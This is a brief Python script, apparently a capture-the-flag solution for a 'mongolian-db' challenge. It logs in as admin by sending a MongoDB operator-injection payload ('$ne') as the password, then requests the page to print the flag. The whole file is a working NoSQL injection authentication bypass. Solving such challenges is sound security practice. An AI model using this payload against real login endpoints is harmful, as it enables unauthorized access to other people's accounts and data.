import requests

s = requests.Session()

s.post(
    "https://mongolian-db.chal.fallctf.com/login",
    json={"username": "admin", "password": {"$ne": "random guess"}},
)

r = s.get(
    "https://mongolian-db.chal.fallctf.com"
)  # any request gets caught by the middleware and returns the flag
print(r.text)
